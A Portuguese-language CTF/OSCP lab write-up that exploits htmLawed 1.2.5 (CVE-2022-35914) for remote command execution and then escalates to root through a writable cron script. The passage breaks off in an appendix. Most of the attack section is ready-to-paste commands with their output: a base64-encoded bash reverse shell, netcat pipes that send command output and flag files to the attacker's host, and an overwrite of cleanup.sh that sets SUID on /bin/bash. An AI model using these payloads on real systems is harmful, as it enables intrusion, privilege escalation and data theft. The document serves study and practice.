---
tags: [writeup, offsec, oscp, ctf, rce, cve-2022-35914, htmlawed, cron, suid, privesc, linux]
alvo: 192.168.134.190
hostname: law
servico: "Apache 2.4.56 (porta 80) + OpenSSH 8.4p1 (porta 22)"
aplicacao: "htmLawed 1.2.5 (test page)"
cve: CVE-2022-35914
nivel: Fácil
status: Concluída (root)
data: 2026-07-17
atacante_ip: 192.168.45.240 (tun0)
---

# Law — htmLawed CVE-2022-35914 (RCE) → Cron cleanup.sh → root

> Máquina de laboratório OffSec. Cadeia curta e limpa: uma aplicação web de teste do
> **htmLawed 1.2.5** exposta na porta 80, vulnerável a **injeção de comando via o parâmetro
> `hhook` (CVE-2022-35914)**, dá shell como `www-data`. A escalação sai de um **script de
> limpeza (`/var/www/cleanup.sh`) que o root executa por cron** e que — por erro de
> permissão — pertence ao próprio `www-data`, permitindo reescrevê-lo para dar SUID ao
> `/bin/bash`.

📂 **Exploit/payload e wordlists criados nesta exploração** estão em [`Artefatos/`](Artefatos/) (`cleanup_sh_payload.sh`).

---

## Índice

- [Pré-requisitos](#pré-requisitos)
- [Como pensar (mapa mental da cadeia)](#como-pensar-mapa-mental-da-cadeia)
- [Descoberta do meu IP e do alvo](#descoberta-do-meu-ip-e-do-alvo)
- [Fase 1 — Reconhecimento de portas](#fase-1--reconhecimento-de-portas)
- [Fase 2 — Enumeração web](#fase-2--enumeração-web)
- [Fase 3 — Entendendo a CVE-2022-35914](#fase-3--entendendo-a-cve-2022-35914)
- [Fase 4 — Exploração: RCE cego e reverse shell](#fase-4--exploração-rce-cego-e-reverse-shell)
- [Fase 5 — Enumeração pós-shell (www-data)](#fase-5--enumeração-pós-shell-www-data)
- [Fase 6 — Escalação de privilégio via cron + cleanup.sh](#fase-6--escalação-de-privilégio-via-cron--cleanupsh)
- [Fase 7 — Root e flags](#fase-7--root-e-flags)
- [Apêndice A — Fazendo o mesmo pela interface gráfica (navegador + DevTools + Burp)](#apêndice-a--fazendo-o-mesmo-pela-interface-gráfica-navegador--devtools--burp)
- [Limpeza](#limpeza)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist — o que sempre observar](#checklist--o-que-sempre-observar)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)
- [Resultado da auditoria do writeup](#resultado-da-auditoria-do-writeup)

---

## Pré-requisitos

Ferramentas e valores assumidos ao longo do documento. Só o **IP do atacante** muda de aluno
para aluno — todos os outros comandos usam valores reais e são copy-paste-ready.

| Item | Valor / versão usada | Objetivo |
|------|----------------------|----------|
| `nmap` | 7.99 | Descoberta de portas e detecção de versão de serviço |
| `curl` | qualquer recente | Enviar as requisições HTTP do exploit e exfiltrar output |
| `whatweb` | qualquer recente | Fingerprint do CMS/stack por assinaturas (o que o `curl -sI` não detecta) |
| `nc` (netcat tradicional) | OpenBSD/traditional | Listener do reverse shell e canal de exfiltração de output |
| `base64` | coreutils | Codificar o payload para não quebrar no transporte HTTP |
| `python3` | 3.x | Parse pontual de HTML na resposta do servidor |
| **IP do atacante** | `192.168.45.240` (interface `tun0`) | **AJUSTE ESTE VALOR** — é o endereço do seu túnel VPN; ver seção de descoberta abaixo |
| IP do alvo | `192.168.134.190` | Fixo desta máquina |

---

## Como pensar (mapa mental da cadeia)

Antes dos comandos, o mapa completo do raciocínio — fixar isto evita "andar às cegas":

```
[80/tcp] Apache serve htmLawed 1.2.5 (página de TESTE pública)
      │
      │  A página de teste do htmLawed expõe TODOS os parâmetros de configuração
      │  do sanitizador via formulário. Um deles é "hook" (hhook): o nome de uma
      │  função PHP que o htmLawed chama internamente. Não há allow-list.
      ▼
[CVE-2022-35914] hhook = exec  +  text = <comando>
      │  → o servidor acaba chamando exec(<comando>)  →  RCE como www-data
      │  (é CEGO: a saída não volta na resposta HTTP → preciso de outro canal)
      ▼
[reverse shell / exfil por nc]  shell como www-data
      │
      │  Primeiro reflexo pós-shell: sudo -l, cron, arquivos graváveis.
      ▼
[/var/www/cleanup.sh] dono = www-data, executado pelo ROOT via cron
      │  → posso REESCREVER o script; o root vai executar o que eu escrever
      ▼
[payload] cleanup.sh passa a conter: chmod u+s /bin/bash
      │  → quando o cron dispara, o root aplica SUID ao /bin/bash
      ▼
[/bin/bash -p]  → euid=0  →  root  →  leio /root/proof.txt
```

A pergunta ofensiva central da privesc é: *"que processo com privilégio mais alto que o meu
toca em algo que eu controlo?"* — aqui, o cron do root toca num script cujo dono sou eu.

---

## Descoberta do meu IP e do alvo

**Objetivo:** todo payload de reverse shell precisa dizer ao alvo "conecte de volta para
ESTE endereço". Esse endereço é o IP da minha interface VPN, não o da minha LAN. Preciso
descobri-lo e confirmá-lo antes de gerar qualquer payload.

```bash
ip addr show tun0 | grep "inet "
```

**Saída real:**

```
    inet 192.168.45.240/24 brd 192.168.45.255 scope global tun0
```

**O que observar:** a interface `tun0` é o túnel OpenVPN do laboratório. O IP `192.168.45.240`
é o que vai em TODO callback. O alvo (`192.168.134.190`) está em outra sub-rede, mas é
roteável pelo túnel — confirmado logo abaixo pelo próprio nmap responder.

> Parâmetros deste comando: `ip addr show tun0` lista a config da interface `tun0`;
> o `| grep "inet "` (com o espaço depois de `inet`) filtra só a linha do endereço IPv4,
> descartando a linha `inet6`. Se sua VPN usa outra interface (ex: `tun1`), ajuste o nome.

---

## Fase 1 — Reconhecimento de portas

### Etapa 1 — Descoberta rápida de todas as portas

**Objetivo:** o `nmap` é o mapeador de rede padrão; aqui quero apenas saber *quais* portas
estão abertas, o mais rápido possível, antes de gastar tempo com detecção de versão.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.134.190
```

| Parâmetro | O que faz | Por que usamos aqui |
|-----------|-----------|---------------------|
| `-p-` | Varre as 65535 portas TCP | Não quero perder um serviço em porta alta |
| `--open` | Mostra só portas abertas | Remove ruído de `closed`/`filtered` |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Força ritmo alto de envio |
| `-Pn` | Pula o ping de descoberta | Trata o host como vivo mesmo se ICMP bloqueado — não perde o alvo |
| `-n` | Não resolve DNS | Economiza tempo, evita esperas de resolução |

**Saída real:**

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 14.73 seconds
```

**O que observar:** só duas portas — **22 (SSH)** e **80 (HTTP)**. SSH raramente é o vetor
inicial sem credenciais; a superfície de ataque está quase certamente na **web (80)**. Anoto
`22,80` para digitar manualmente na etapa 2 (valores reais, não variável — mais legível e
copy-paste-ready).

### Etapa 2 — Detecção de versão nas portas encontradas

**Objetivo:** agora quero a *versão exata* de cada serviço — é a versão que leva ao CVE certo —
e rodar os scripts NSE padrão, que já extraem título de página, certificados, etc.

```bash
nmap -p22,80 -sC -sV -oN /tmp/nmap_192.168.134.190.txt 192.168.134.190
```

| Parâmetro | O que faz | Por que usamos aqui |
|-----------|-----------|---------------------|
| `-p22,80` | Só as portas abertas da etapa 1 | Valores reais digitados à mão, não `$ports` |
| `-sC` | Roda os scripts NSE default | Pega `http-title`, hostkeys SSH, etc. |
| `-sV` | Detecta versão do serviço | A versão exata é o que casa com o CVE |
| `-oN arquivo` | Salva saída em formato normal | Registro para consulta posterior |

**Saída real:**

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.56 ((Debian))
|_http-title: htmLawed (1.2.5) test
|_http-server-header: Apache/2.4.56 (Debian)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**O que observar — e aqui já está o achado principal:** o script `http-title` retornou
**`htmLawed (1.2.5) test`**. Isso é ouro: temos o nome da aplicação (**htmLawed**), a
**versão exata (1.2.5)** e a palavra **`test`** — indicando que a *página de teste* pública do
htmLawed está exposta. Isso é uma configuração perigosa por si só, pois a página de teste dá
acesso a toda a configuração interna do sanitizador.

**Por quê:** com aplicação + versão exata em mãos, o CLAUDE.md manda ir *direto* para
searchsploit/CVE — não gastar tempo com feroxbuster (regra P2/P10). O próximo passo é apenas
confirmar o fingerprint e então estudar o CVE do htmLawed 1.2.5.

---

## Fase 2 — Enumeração web

**Objetivo:** confirmar com uma segunda ferramenta o que o nmap sugeriu (o servidor pode
mentir no title) e ver cabeçalhos/cookies que revelem stack e sessão.

```bash
curl -sI http://192.168.134.190 | grep -iE "server|x-powered|location|set-cookie"
```

| Elemento | O que faz | Por que usamos aqui |
|----------|-----------|---------------------|
| `curl -sI` | Requisição só de cabeçalhos (`-I` = HEAD), `-s` silencioso | Quero apenas os headers, sem baixar o corpo |
| `\|` (pipe) | Encadeia a saída do `curl` na entrada do `grep` | Filtra as linhas relevantes |
| `grep -iE "..."` | `-i` ignora maiúsc/minúsc, `-E` regex estendida | Pega só server/powered/location/cookie |

**Saída real:**

```
Server: Apache/2.4.56 (Debian)
Set-Cookie: sid=q5u9q9gbnvdkhololtc06c5t80; path=/
Set-Cookie: sid=uaem3qujj4aui498ssk7t8kkr0; path=/
```

**O que observar:** confirma Apache 2.4.56 e mostra que a aplicação usa um cookie de sessão
chamado **`sid`**. Guardo isso: a página de teste do htmLawed protege o formulário com um par
**`sid` (cookie) + `token` (campo oculto)** — vou precisar de ambos, frescos, para o POST do
exploit passar.

**Objetivo (segunda ferramenta):** o `whatweb` tem uma base de assinaturas e identifica
frameworks/CMS que o `curl -sI` não detecta — é a confirmação independente do fingerprint.

```bash
whatweb http://192.168.134.190
```

**Saída real (limpa de códigos de cor):**

```
http://192.168.134.190 [200 OK] Apache[2.4.56], Cookies[sid],
HTTPServer[Debian Linux][Apache/2.4.56 (Debian)], IP[192.168.134.190],
Title[htmLawed (1.2.5) test]
```

**O que observar:** `Title[htmLawed (1.2.5) test]` bate com o nmap. Aplicação e versão
**confirmadas por duas fontes** → não há necessidade de feroxbuster. Sigo direto ao CVE.

> **Nota de conhecimento implícito:** a página principal da aplicação é servida em `/` e
> também responde em `/index.php`. Confirmei os caminhos que existem com um laço de códigos
> HTTP (abaixo). O nome clássico do arquivo de teste do htmLawed é `htmLawedTest.php`, mas
> nesta máquina esse nome retorna 404 — a lógica de teste está embutida no `index.php`. Por
> isso todos os POSTs do exploit vão para `/index.php`.

```bash
for p in "" "htmLawedTest.php" "index.php"; do CODE=$(curl -so /dev/null -w "%{http_code}" "http://192.168.134.190/$p"); echo "$CODE -> /$p"; done
```

| Elemento | O que faz |
|----------|-----------|
| `for p in ... ; do ... done` | Laço que testa cada caminho da lista |
| `curl -so /dev/null` | `-s` silencioso, `-o /dev/null` descarta o corpo (só quero o código) |
| `-w "%{http_code}"` | Imprime apenas o código de status HTTP |

**Saída real:**

```
200 -> /
404 -> /htmLawedTest.php
200 -> /index.php
```

**Decisão tomada com base nisso:** o endpoint do exploit é **`/index.php`** (o
`htmLawedTest.php` não existe aqui). Sigo com esse caminho no POST.

---

## Fase 3 — Entendendo a CVE-2022-35914

> Esta seção explica o CONCEITO da vulnerabilidade do zero, antes de qualquer comando de
> ataque — como o padrão de writeup exige. Se você já domina a CVE, pule para a Fase 4.

### O que é o htmLawed

O **htmLawed** é uma biblioteca PHP que *higieniza HTML* (remove tags/atributos perigosos de
um HTML enviado por usuário — uma defesa contra XSS). Ele acompanha um arquivo de **página de
teste** (`htmLawedTest.php`, aqui embutido no `index.php`) para os desenvolvedores brincarem
com as opções de configuração pelo navegador. **Essa página de teste nunca deveria estar num
servidor de produção acessível** — ela é a origem de tudo.

### O bug (nível do código)

O htmLawed aceita um array de configuração `$C`. Um dos parâmetros de configuração é o
**`hook`**: o *nome de uma função PHP* que o htmLawed deve chamar internamente durante o
processamento, para o desenvolvedor poder customizar o comportamento. Internamente o htmLawed
faz algo equivalente a:

```php
if ($C['hook']) { $C = call_user_func($C['hook'], $C); }
```

Ou seja: ele chama a função **cujo nome está em `$C['hook']`**, sem nenhuma lista de funções
permitidas (allow-list). A página de teste, por sua vez, joga os parâmetros do formulário
direto dentro de `$C` — inclusive o campo `hhook` (que vira `$C['hook']`) e o campo `text`.

O resultado prático: se eu enviar `hhook=exec` e `text=id`, a aplicação acaba executando
uma função PHP `exec` recebendo o meu texto — ou seja, **executa comandos do sistema
operacional**. Funções PHP como `exec()`, `system()`, `passthru()`, `shell_exec()` rodam o
argumento no shell do servidor. Isso é **RCE (Remote Code Execution)**.

> **Analogia:** é como um formulário que pergunta "qual função você quer que eu execute?" e
> obedece a qualquer resposta — inclusive "execute este comando no meu terminal".

### Por que o exploit é *cego*

Vou usar `hhook=exec`. A função PHP `exec()` **não imprime** a saída do comando na página
(diferente de `system()`/`passthru()`, ela só retorna a última linha para uma variável). Logo,
mesmo com o comando rodando com sucesso, **a resposta HTTP volta vazia**. Isso define a
estratégia: preciso de um **canal secundário** para ver o resultado — ou um reverse shell, ou
mandar o alvo me enviar o output por `nc`. É exatamente o que a Fase 4 faz.

### Origem do vetor confirmada

Este não é só teoria: o próprio Metasploit traz um módulo para a mesma CVE
(`exploit/linux/http/glpi_htmlawed_php_injection`), cujo corpo de POST é:

```ruby
'vars_post' => {
  'token' => @token,
  'text'  => cmd,
  'hhook' => 'exec',
  'sid'   => @sid
}
```

**Referências:**
- NVD: https://nvd.nist.gov/vuln/detail/CVE-2022-35914
- Módulo Metasploit local: `/usr/share/metasploit-framework/modules/exploits/linux/http/glpi_htmlawed_php_injection.rb`

Isso me deu o formato exato do POST: os quatro campos `token`, `text`, `hhook`, `sid`.

---

## Fase 4 — Exploração: RCE cego e reverse shell

### 4.1 — Obter `token` e `sid` frescos

**Objetivo:** a página protege o formulário com um `token` (campo oculto, muda a cada carga da
página) e um cookie `sid`. O POST do exploit precisa dos dois **da mesma sessão**, senão é
rejeitado. Então primeiro carrego a página guardando o cookie e extraio o token.

```bash
curl -s -c /tmp/hc.txt http://192.168.134.190/index.php | grep -oE 'value="[a-f0-9]{32}"' | grep -oE '[a-f0-9]{32}' | head -1
```

| Elemento | O que faz | Por que usamos aqui |
|----------|-----------|---------------------|
| `curl -s -c /tmp/hc.txt` | `-c` grava os cookies recebidos no arquivo | Captura o `sid` da sessão |
| `grep -oE 'value="[a-f0-9]{32}"'` | `-o` imprime só o trecho casado, `-E` regex | Isola o campo `value="<hash>"` do token |
| segundo `grep -oE '[a-f0-9]{32}'` | Extrai só o hash de 32 hex | Remove o `value="..."` ao redor |
| `head -1` | Primeira ocorrência | Há vários campos de 32 hex na página; o token é o primeiro relevante |

O `sid` correspondente é lido do arquivo de cookies:

```bash
grep sid /tmp/hc.txt | awk '{print $NF}' | head -1
```

- `awk '{print $NF}'` → imprime o **último campo** (`NF` = number of fields) de cada linha do
  arquivo de cookies (o valor do cookie fica na última coluna do formato Netscape).

### 4.2 — Provar o RCE (blind) e montar o listener

Como o exploit é cego, o teste definitivo é pedir ao alvo que **conecte de volta** para mim.
Primeiro subo o listener; depois disparo o payload.

**Objetivo do `nc`:** o netcat abre uma porta local que fica *escutando*. Quando o alvo executa
o reverse shell, ele conecta nessa porta e me entrega um shell interativo.

```bash
nc -lnvp 4455
```

| Parâmetro | O que faz |
|-----------|-----------|
| `-l` | Modo listen (servidor) |
| `-n` | Não resolve DNS (mais rápido) |
| `-v` | Verboso (mostra a conexão quando chega) |
| `-p 4455` | Porta local de escuta |

**Gero o payload de reverse shell** e o codifico em base64 para não quebrar no transporte HTTP
(caracteres como `>`, `&`, `/` e espaços causam problemas ao passar por URL-encoding e pela
camada do htmLawed):

```bash
echo -n 'bash -i >& /dev/tcp/192.168.45.240/4455 0>&1' | base64 -w0
```

| Elemento | O que faz | Por que importa |
|----------|-----------|-----------------|
| `echo -n` | Imprime SEM adicionar quebra de linha no final | Crítico: um `\n` a mais mudaria o base64 e injetaria lixo no comando |
| `base64 -w0` | Codifica em base64 **sem quebrar em linhas** de 76 chars | `-w0` mantém tudo numa linha só, senão o payload viria picotado |
| `bash -i` | Shell bash interativo | Necessário para um shell utilizável |
| `>& /dev/tcp/IP/PORTA` | Redireciona stdout+stderr para um socket TCP (recurso do bash) | É o "reverse" — o alvo abre a conexão para mim |
| `0>&1` | Redireciona stdin para o mesmo socket | Fecha o loop: eu digito e o alvo recebe |

**Saída real (o base64 gerado):**

```
YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjQ1LjI0MC80NDU1IDA+JjE=
```

### 4.3 — Disparar o exploit

⚠️ **Payload executado NO ALVO — não rode este bloco isoladamente na sua máquina.** O comando
`curl` abaixo roda no atacante; o que vai *dentro* do campo `text` é o que o servidor
executa. O fluxo de transporte é:

```
[atacante] curl  →  POST HTTP /index.php  →  campo text  →  htmLawed chama exec()  →  [alvo] bash
```

```bash
B64='YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjQ1LjI0MC80NDU1IDA+JjE='
TOKEN=$(curl -s -c /tmp/hc.txt http://192.168.134.190/index.php | grep -oE 'value="[a-f0-9]{32}"' | grep -oE '[a-f0-9]{32}' | head -1)
SID=$(grep sid /tmp/hc.txt | awk '{print $NF}' | head -1)
curl -s -b "sid=$SID" http://192.168.134.190/index.php \
  --data-urlencode "token=$TOKEN" \
  --data-urlencode "hhook=exec" \
  --data-urlencode "text=echo $B64 | base64 -d | bash" \
  --data-urlencode "sid=$SID" -o /dev/null
```

| Elemento | O que faz | Por que usamos aqui |
|----------|-----------|---------------------|
| `-b "sid=$SID"` | Envia o cookie de sessão | O POST precisa casar a sessão do token |
| `--data-urlencode "campo=valor"` | Envia campo de formulário com URL-encoding automático | Protege caracteres especiais do payload |
| `hhook=exec` | Define a função-hook como `exec` | **É o coração da CVE**: manda o htmLawed chamar `exec()` |
| `text=echo <b64> \| base64 -d \| bash` | O comando que o `exec()` roda | Decodifica e executa o reverse shell |
| `-o /dev/null` | Descarta a resposta HTTP | A resposta vem vazia (exploit cego); não interessa |

Detalhe do `text`: no alvo, `echo <b64>` imprime o base64, o `| base64 -d` (o `-d` =
**decode**) reconstrói o comando `bash -i >& ...`, e o `| bash` o executa. Uso base64 para o
comando atravessar HTTP e o htmLawed sem ser mutilado.

**Saída real no listener `nc`:**

```
listening on [any] 4455 ...
connect to [192.168.45.240] from (UNKNOWN) [192.168.134.190] 56636
bash: cannot set terminal process group (547): Inappropriate ioctl for device
bash: no job control in this shell
www-data@law:/var/www/html$
```

**O que observar:** conexão vinda de `192.168.134.190` (o alvo) → o RCE funcionou. Estou como
**`www-data`** no host **`law`**, em `/var/www/html`. Os avisos de `terminal process group`/
`no job control` são normais num shell não-interativo e não impedem a enumeração.

> **Nota de troubleshooting (tentativa-e-erro real):** minha primeira tentativa usou
> `hhook=system` e olhei a resposta HTTP esperando ver a saída do `id` — veio **vazia**. Foi o
> que me lembrou que o vetor documentado usa `exec` (que não ecoa saída) e que o exploit é
> **cego**. Conclusão: parar de procurar output na resposta e mudar para um canal externo
> (reverse shell / exfil por `nc`), que é o que passou a funcionar.

---

## Fase 5 — Enumeração pós-shell (www-data)

**Objetivo:** com shell de `www-data`, o primeiro reflexo é mapear a superfície de escalação
(regra de ouro: `sudo -l` primeiro; depois cron, arquivos graváveis, flags). O shell do `nc`
é interativo e desconfortável para colar comandos longos; então uso o próprio RCE como um
**executor de comandos**, exfiltrando a saída por um segundo `nc` (mais confiável que lutar
com um PTY instável — regra P8 do CLAUDE.md).

### 5.1 — O canal de exfiltração

⚠️ **Payload executado NO ALVO.** A ideia: abro um listener em `4456` no atacante e faço o
alvo canalizar (`|`) o resultado dos comandos para dentro dele com `nc IP 4456`.

```bash
# 1) atacante: escuta e grava o que chegar
timeout 25 nc -lnvp 4456 > /tmp/enum_out.txt 2>/dev/null &
```

| Elemento | O que faz |
|----------|-----------|
| `timeout 25` | Mata o `nc` após 25s (senão fica pendurado esperando) |
| `> /tmp/enum_out.txt` | Redireciona (sobrescreve) o que chega para o arquivo |
| `2>/dev/null` | Descarta mensagens de erro do `nc` |
| `&` (no fim) | Roda em background para o terminal continuar livre |

```bash
# 2) atacante: monta o comando a rodar no alvo, codifica e dispara via RCE
CMD='{ id; echo "==SUDO=="; sudo -l 2>&1; echo "==CRON=="; cat /etc/crontab; echo "==VARWWW=="; ls -la /var/www/; echo "==CLEANUP=="; cat /var/www/cleanup.sh 2>/dev/null; echo "==FLAGS=="; find / -maxdepth 4 -name "*.txt" 2>/dev/null | grep -iE "flag|local|proof|user|root"; } | nc 192.168.45.240 4456'
B64=$(echo -n "$CMD" | base64 -w0)
TOKEN=$(curl -s -c /tmp/hc.txt http://192.168.134.190/index.php | grep -oE 'value="[a-f0-9]{32}"' | grep -oE '[a-f0-9]{32}' | head -1)
SID=$(grep sid /tmp/hc.txt | awk '{print $NF}' | head -1)
curl -s -b "sid=$SID" http://192.168.134.190/index.php --data-urlencode "token=$TOKEN" --data-urlencode "hhook=exec" --data-urlencode "text=echo $B64 | base64 -d | bash" --data-urlencode "sid=$SID" -o /dev/null
```

Elementos novos deste comando composto:

| Elemento | O que faz | Por que importa |
|----------|-----------|-----------------|
| `{ cmd1; cmd2; ... }` | Agrupa vários comandos; a saída conjunta pode ser canalizada | Mando tudo de uma vez e recebo num único fluxo |
| `sudo -l 2>&1` | Lista o que posso rodar com sudo; `2>&1` junta os erros na saída | Preciso ver a mensagem mesmo se falhar |
| `find / -maxdepth 4 -name "*.txt" 2>/dev/null` | Procura `.txt` até 4 níveis; `2>/dev/null` esconde erros de permissão | Flags em locais não-padrão (regra P9) |
| `grep -iE "flag\|local\|proof..."` | Filtra nomes prováveis de flag | OffSec usa `local.txt`/`proof.txt` |
| `\| nc 192.168.45.240 4456` | Envia a saída agregada para o meu listener | **É o canal de exfiltração** |

**Saída real recebida em `/tmp/enum_out.txt`:**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
==SUDO==
...
sudo: a password is required
==CRON==
# /etc/crontab: system-wide crontab
...
17 *	* * *	root    cd / && run-parts --report /etc/cron.hourly
25 6	* * *	root	test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
...
==VARWWW==
total 20
drwxr-xr-x  3 root     root     4096 Aug 25  2023 .
drwxr-xr-x 12 root     root     4096 Aug 24  2023 ..
-rwxr-xr-x  1 www-data www-data   82 Aug 25  2023 cleanup.sh
drwxr-xr-x  2 www-data www-data 4096 Aug 25  2023 html
-rw-r--r--  1 www-data www-data   33 Jul 17 11:17 local.txt
==CLEANUP==
#!/bin/bash

rm -rf /var/log/apache2/error.log
rm -rf /var/log/apache2/access.log
==FLAGS==
/var/www/local.txt
```

> **(Saída condensada — a real é maior.)** Os `...` acima marcam trechos encurtados para
> caber no documento: o cabeçalho completo do `sudo -l` (a "lecture" padrão do sudo), as
> demais linhas de exemplo do `/etc/crontab` e o resto da listagem. Nada relevante para a
> cadeia foi omitido — os quatro achados úteis (id, sudo fechado, cleanup.sh gravável,
> local.txt) estão inteiros.

**O que observar (o raciocínio manual):**

1. **`sudo -l`** exige senha (`a password is required`) → esse vetor está fechado. Descarto.
2. **`/etc/crontab`** só mostra os jobs padrão do sistema (hourly/daily) — nenhum
   `cleanup.sh` visível aqui. Isso é uma pista de que o job que roda o `cleanup.sh` está no
   **crontab do próprio root** (`/var/spool/cron/crontabs/root`, ilegível para www-data), não
   no `/etc/crontab` global.
3. **`/var/www/cleanup.sh`** é o achado: permissões **`-rwxr-xr-x` com dono e grupo
   `www-data`**. Ou seja, **eu (www-data) posso reescrever esse arquivo**. Seu conteúdo é um
   script inócuo de limpeza de logs do Apache — exatamente o tipo de script que um admin agenda
   no cron **como root**.
4. **`/var/www/local.txt`** é a flag de usuário (33 bytes = hash MD5 + `\n`).

**A hipótese ofensiva formada:** *se o root executa `cleanup.sh` periodicamente via cron, e o
arquivo é meu, então tudo o que eu escrever nele será executado como root.* Preciso confirmar
que ele realmente é executado — a próxima fase faz isso na prática (o teste discriminante é:
injetar um efeito observável e ver se ele acontece sozinho).

### 5.2 — Ler a flag de usuário

⚠️ **Payload executado NO ALVO.**

```bash
# (mesmo esqueleto de exfil por nc do 5.1, trocando o comando por:)
cat /var/www/local.txt | nc 192.168.45.240 4456
```

**Saída real:**

```
09d1dbca03f9d271ab3846fe967783aa
```

> **flag de usuário:** `09d1dbca03f9d271ab3846fe967783aa`

---

## Fase 6 — Escalação de privilégio via cron + cleanup.sh

### 6.1 — Estado inicial do `/bin/bash` (o "número mágico" de partida)

Antes de injetar, registro o estado atual do `/bin/bash` — é o valor de referência para
*comprovar* que o cron rodou (a mudança nas permissões é a evidência).

⚠️ **Payload executado NO ALVO.**

```bash
ls -la /bin/bash | nc 192.168.45.240 4456
```

**Saída real:**

```
-rwxr-xr-x 1 root root 1234376 Mar 27  2022 /bin/bash
```

**O que observar:** dono `root`, **sem** bit SUID (`-rwxr-xr-x`, não `-rwsr-xr-x`). Guardo isto:
quando o `s` aparecer no lugar do primeiro `x`, saberei que meu payload rodou como root.

### 6.2 — Injetar o payload SUID no `cleanup.sh`

**A ideia:** reescrevo `cleanup.sh` para que, ao ser executado pelo root, ele **ligue o bit
SUID no `/bin/bash`**. Um binário SUID roda com os privilégios do *dono* (root), não de quem o
chama — então, depois disso, qualquer usuário pode virar root com `/bin/bash -p`.

⚠️ **COMANDO DESTRUTIVO — sobrescreve o `cleanup.sh` do alvo.** Executado NO ALVO. (Em uma
avaliação real, guardaria o conteúdo original — mostrado na Fase 5 — para restaurar depois.)

```bash
printf '#!/bin/bash\nchmod u+s /bin/bash\n' > /var/www/cleanup.sh
```

| Elemento | O que faz | Por que usamos aqui |
|----------|-----------|---------------------|
| `printf '...\n...\n'` | Imprime texto interpretando `\n` como quebra de linha real | Gera um script de 2 linhas sem precisar de editor |
| `#!/bin/bash` | Shebang | Faz o cron executá-lo como script bash |
| `chmod u+s /bin/bash` | Liga o bit **SUID** (`u+s`) no `/bin/bash` | Como o dono é root, o bash passará a rodar como root |
| `>` | Redireciona **sobrescrevendo** o arquivo | Substitui o conteúdo antigo pelo payload |

**Verificação — reli o arquivo logo após escrever, exfiltrando por `nc`:**

```bash
cat /var/www/cleanup.sh | nc 192.168.45.240 4456
```

**Saída real:**

```
#!/bin/bash
chmod u+s /bin/bash
```

**Decisão:** o payload está gravado corretamente. Agora só resta esperar o cron do root
disparar e observar o `/bin/bash` ganhar o SUID.

### 6.3 — Esperar o cron e confirmar o SUID (teste discriminante)

**Objetivo:** provar que o cron realmente executa `cleanup.sh` como root — a evidência é o bit
SUID aparecer. Faço polling do `ls -la /bin/bash` até ver o `s`.

⚠️ **Payload executado NO ALVO** (loop de verificação, um disparo por iteração):

```bash
ls -la /bin/bash | nc 192.168.45.240 4456
```

**Saída real (primeira verificação já mostrou a mudança):**

```
-rwsr-xr-x 1 root root 1234376 Mar 27  2022 /bin/bash
```

**O que observar:** o primeiro `x` do dono virou **`s`** (`-rw**s**r-xr-x`). Comparando com o
estado inicial (`-rwxr-xr-x`) da seção 6.1, isto **prova** que:
1. o `cleanup.sh` é de fato executado pelo cron;
2. é executado como **root** (só root pode dar SUID a um arquivo de root);
3. meu payload rodou.

O intervalo do cron nesta máquina é curto (o SUID já estava presente na primeira checagem
poucos segundos depois da injeção).

---

## Fase 7 — Root e flags

Com o `/bin/bash` SUID de dono root, invoco-o com `-p` para **preservar o EUID privilegiado**.

**Objetivo do `-p`:** por padrão, o bash *rebaixa* seus privilégios ao iniciar (dropa o EUID
para o UID real). A flag `-p` desativa esse rebaixamento — assim o shell mantém `euid=0`.

⚠️ **Payload executado NO ALVO.**

```bash
/bin/bash -p -c "id; echo ==ROOT==; cat /root/proof.txt; ls -la /root/" | nc 192.168.45.240 4456
```

| Elemento | O que faz | Por que usamos aqui |
|----------|-----------|---------------------|
| `/bin/bash -p` | Abre o bash preservando o EUID | Sem `-p`, o SUID seria descartado e eu continuaria www-data |
| `-c "..."` | Executa a string de comandos e sai | Rodo tudo num único disparo do RCE |
| `id` | Mostra UID/EUID atuais | Prova o `euid=0` |
| `cat /root/proof.txt` | Lê a flag de root | Só possível com EUID root |

**Saída real:**

```
uid=33(www-data) gid=33(www-data) euid=0(root) groups=33(www-data)
==ROOT==
a976479e64f5606c0738b9d93cc903cf
total 36
drwx------  3 root root 4096 Jul 17 11:17 .
drwxr-xr-x 18 root root 4096 Jun  7  2023 ..
lrwxrwxrwx  1 root root    9 Aug 24  2023 .bash_history -> /dev/null
-rw-r--r--  1 root root  571 Apr 10  2021 .bashrc
...
-rw-------  1 root root 1493 Aug 25  2023 .viminfo
-rw-r--r--  1 root root   33 Jul 17 11:17 proof.txt
```

> **(Saída condensada — a real é maior.)** Os `...` na listagem de `/root/` cortam apenas
> arquivos de configuração irrelevantes (`.bashrc`, `.profile`, `.selected_editor`, `.local/`,
> `email3.txt`). O que importa — `proof.txt` e o modo `drwx------` do diretório — está visível.

**O que observar:** `euid=0(root)` — mesmo com `uid` real ainda `33(www-data)`, o **EUID é
root**, o que basta para ler qualquer arquivo do sistema. Consegui listar `/root/` (modo
`drwx------`, só root entra) e ler `proof.txt`.

> **flag de root:** `a976479e64f5606c0738b9d93cc903cf`

**Resumo das flags:**

| Flag | Caminho | Valor |
|------|---------|-------|
| Usuário | `/var/www/local.txt` | `09d1dbca03f9d271ab3846fe967783aa` |
| Root | `/root/proof.txt` | `a976479e64f5606c0738b9d93cc903cf` |

---

## Apêndice A — Fazendo o mesmo pela interface gráfica (navegador + DevTools + Burp)

> Todo o ataque acima foi feito por linha de comando (`curl` + `nc`). Muita gente prefere —
> ou aprende melhor — **explorando pela interface gráfica**: o htmLawed *é uma página web com
> formulário*, então boa parte da enumeração pode ser feita clicando no navegador. Esta seção
> mapeia cada passo do CLI ao seu equivalente na GUI.
>
> **Aviso de reprodutibilidade:** a exploração real desta máquina foi feita pelo CLI. Os
